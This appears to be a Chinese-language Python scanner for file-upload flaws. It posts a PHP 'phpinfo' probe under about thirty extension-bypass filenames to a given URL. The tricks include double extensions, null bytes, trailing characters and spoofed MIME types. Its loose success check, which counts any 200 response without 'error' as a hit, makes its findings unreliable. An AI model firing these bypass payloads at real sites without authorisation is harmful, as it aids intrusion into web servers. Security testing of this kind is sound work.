#!/usr/bin/env python3
import requests
import os

class FileUploadScanner:
    def __init__(self, timeout=10):
        self.timeout = timeout
        self.test_files = [
            ('test.php', '<?php phpinfo(); ?>', 'text/plain'),
            ('test.php5', '<?php phpinfo(); ?>', 'text/plain'),
            ('test.phtml', '<?php phpinfo(); ?>', 'text/plain'),
            ('test.php3', '<?php phpinfo(); ?>', 'text/plain'),
            ('test.php4', '<?php phpinfo(); ?>', 'text/plain'),
            ('test.php7', '<?php phpinfo(); ?>', 'text/plain'),
            ('test.txt', '<?php phpinfo(); ?>', 'text/plain'),
            ('test.jpg', '<?php phpinfo(); ?>', 'image/jpeg'),
            ('test.png', '<?php phpinfo(); ?>', 'image/png'),
            ('test.gif', '<?php phpinfo(); ?>', 'image/gif'),
            ('test.php.jpg', '<?php phpinfo(); ?>', 'image/jpeg'),
            ('test.jpg.php', '<?php phpinfo(); ?>', 'image/jpeg'),
            ('test._php', '<?php phpinfo(); ?>', 'text/plain'),
            ('test..php', '<?php phpinfo(); ?>', 'text/plain'),
            ('test.php/', '<?php phpinfo(); ?>', 'text/plain'),
            ('test.php\\', '<?php phpinfo(); ?>', 'text/plain'),
            ('test%20.php', '<?php phpinfo(); ?>', 'text/plain'),
            ('test%00.php', '<?php phpinfo(); ?>', 'text/plain'),
            ('test.php%00.jpg', '<?php phpinfo(); ?>', 'image/jpeg'),
            ('test', '<?php phpinfo(); ?>', 'text/plain'),
            ('test.<>php', '<?php phpinfo(); ?>', 'text/plain'),
            ('test;php', '<?php phpinfo(); ?>', 'text/plain'),
            ('test|php', '<?php phpinfo(); ?>', 'text/plain'),
            ('test"php', '<?php phpinfo(); ?>', 'text/plain'),
            ('test`php', '<?php phpinfo(); ?>', 'text/plain'),
            ('test\'php', '<?php phpinfo(); ?>', 'text/plain'),
            ('test.php?', '<?php phpinfo(); ?>', 'text/plain'),
            ('test.php*', '<?php phpinfo(); ?>', 'text/plain'),
            ('test.php@', '<?php phpinfo(); ?>', 'text/plain'),
            ('test.php.', '<?php phpinfo(); ?>', 'text/plain'),
            ('test.php ', '<?php phpinfo(); ?>', 'text/plain')
        ]
    
    def scan(self, url):
        results = []
        
        for filename, content, content_type in self.test_files:
            try:
                files = {'file': (filename, content, content_type)}
                response = requests.post(url, files=files, timeout=self.timeout)
                
                if self.detect_upload_success(response, filename):
                    results.append({
                        'type': '文件上传漏洞',
                        'payload': filename,
                        'url': url,
                        'severity': '高危',
                        'method': 'POST',
                        'content_type': content_type
                    })
            except Exception:
                pass
        
        return results
    
    def detect_upload_success(self, response, filename):
        success_patterns = [
            '上传成功',
            '文件已保存',
            'upload success',
            'File uploaded',
            'success',
            'ok',
            filename
        ]
        
        for pattern in success_patterns:
            if pattern.lower() in response.text.lower():
                return True
        
        if response.status_code == 200 and 'error' not in response.text.lower():
            return True
        
        return False

def main():
    import argparse
    
    parser = argparse.ArgumentParser(description='文件上传后缀绕过检测工具')
    parser.add_argument('-u', '--url', required=True, help='目标URL')
    
    args = parser.parse_args()
    
    scanner = FileUploadScanner()
    results = scanner.scan(args.url)
    
    if results:
        print(f'发现文件上传漏洞:')
        for result in results:
            print(f'  [{result["severity"]}] {result["type"]}: {result["payload"]}')
    else:
        print('未发现文件上传漏洞')

if __name__ == '__main__':
    main()